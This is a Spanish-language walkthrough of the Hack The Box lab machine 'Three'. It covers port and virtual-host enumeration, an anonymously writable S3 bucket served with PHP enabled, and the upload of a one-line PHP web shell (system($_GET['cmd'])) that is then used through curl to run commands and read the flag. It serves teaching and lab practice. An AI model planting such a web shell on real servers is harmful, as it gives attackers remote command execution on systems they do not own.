---
title: "Three: de un bucket S3 a una web shell"
description: "Resolución de la máquina Three de Hack The Box: enumeración de un sitio web, subdominios, un bucket S3 expuesto y una web shell PHP."
pubDate: 2026-11-15
category: "laboratorios"
draft: false
---

# Hack The Box: Three

Esta es mi resolución de la máquina **Three** de Hack The Box. El objetivo es obtener acceso al servidor a partir de un sitio web con una página de banda musical, pasando por la enumeración de subdominios y un bucket S3 que permite subir archivos.

> Sustituí la IP del laboratorio por `$IP`. Usá la que te asigne tu sesión de HTB.

## 1. Enumeración de puertos

Empecé con un escaneo de versiones y scripts por defecto sobre los puertos más comunes:

```bash
nmap -sV -sC -Pn $IP
```

Resultado relevante:

| Puerto | Servicio | Versión |
| ------ | -------- | ------- |
| 22/tcp | SSH | OpenSSH 7.6p1 (Ubuntu) |
| 80/tcp | HTTP | Apache httpd 2.4.29 (Ubuntu) |

El puerto 80 muestra un título: **The Toppers**. Es el primer punto de entrada.

## 2. Enumeración del sitio web

Busqué directorios con `gobuster`, usando un diccionario común:

```bash
gobuster dir -u http://$IP/ -w /usr/share/dirb/wordlists/common.txt
```

Encontré `/images` y `/index.php`. El resto respondió 403 (acceso prohibido). No aparecieron rutas interesantes, así que revisé la respuesta de la página principal:

```bash
curl -i http://$IP/index.php
```

La página tiene formularios y enlaces que apuntan a un dominio concreto. Eso sugiere que el servidor responde según el nombre de host, así que debo buscar **virtual hosts** en lugar de más rutas.

Para esto, las listas de `dirb` no sirvieron. La lista que sí funcionó fue la de subdominios de SecLists:

```bash
gobuster vhost -u http://thetoppers.htb/ -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t 10 --append-domain
```

> Antes de esto, agregá `thetoppers.htb` a `/etc/hosts` apuntando a `$IP`. Sin esa línea, el nombre no resuelve.

El escaneo encontró el subdominio **`s3.thetoppers.htb`**.

## 3. Bucket S3 expuesto

El subdominio `s3` corresponde a un servicio compatible con Amazon S3. Instalé la CLI de AWS y consulté el endpoint sin credenciales:

```bash
aws --endpoint=http://s3.thetoppers.htb s3 ls
```

Apareció un bucket llamado `thetoppers.htb`. Lo primero fue comprobar si podía escribir en él, con un archivo de texto de prueba:

```bash
echo "prueba" > prueba.txt
aws --endpoint-url http://s3.thetoppers.htb --region us-east-1 s3 cp prueba.txt s3://thetoppers.htb/
```

La subida funcionó. Como el sitio usa PHP, el siguiente paso fue confirmar que los archivos del bucket se ejecutan en el servidor web:

```bash
echo '<?php echo "PHP_FUNCIONA"; ?>' > prueba.php
aws --endpoint-url http://s3.thetoppers.htb --region us-east-1 s3 cp prueba.php s3://thetoppers.htb/
```

Si al abrir `http://$IP/prueba.php` se muestra `PHP_FUNCIONA`, el código PHP se ejecuta. El bucket se sirve directamente desde la raíz del sitio.

## 4. Web shell

Con la ejecución confirmada, subí una shell mínima que ejecuta comandos pasados por parámetro:

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
aws --endpoint-url http://s3.thetoppers.htb --region us-east-1 s3 cp shell.php s3://thetoppers.htb/
aws --endpoint-url http://s3.thetoppers.htb --region us-east-1 s3 ls s3://thetoppers.htb/
```

Probé la ejecución de comandos:

```bash
curl "http://$IP/shell.php?cmd=id"
curl "http://$IP/shell.php?cmd=uname%20-a"
curl "http://$IP/shell.php?cmd=pwd"
```

Luego exploré el sistema de archivos para ubicar la bandera:

```bash
curl "http://$IP/shell.php?cmd=ls%20-la%20/var"
curl "http://$IP/shell.php?cmd=ls%20-la%20/var/www"
```

La bandera estaba en la raíz web. La leí con:

```bash
curl "http://$IP/shell.php?cmd=cat%20/var/www/flag.txt"
```

> La bandera no se publica en este artículo para no arruinar la máquina a quien la esté resolviendo.

## Resumen de la cadena de ataque

1. Escaneo de puertos: SSH y HTTP.
2. Enumeración de virtual hosts con `gobuster vhost` y SecLists, que reveló `s3.thetoppers.htb`.
3. Acceso anónimo al bucket S3, con permisos de escritura.
4. El bucket se sirve con PHP habilitado, así que una web shell subida ahí se ejecuta en el servidor.
5. Ejecución de comandos como el usuario del servicio web y lectura de la bandera.

## Lecciones

- Cuando la raíz del sitio no muestra nada útil, conviene probar **subdominios y virtual hosts**, no solo directorios.
- Un bucket S3 con escritura pública es una mala configuración grave: cualquiera puede subir código.
- Un servicio de almacenamiento que se sirve como web y ejecuta PHP mezcla datos con código. No debería hacerlo.
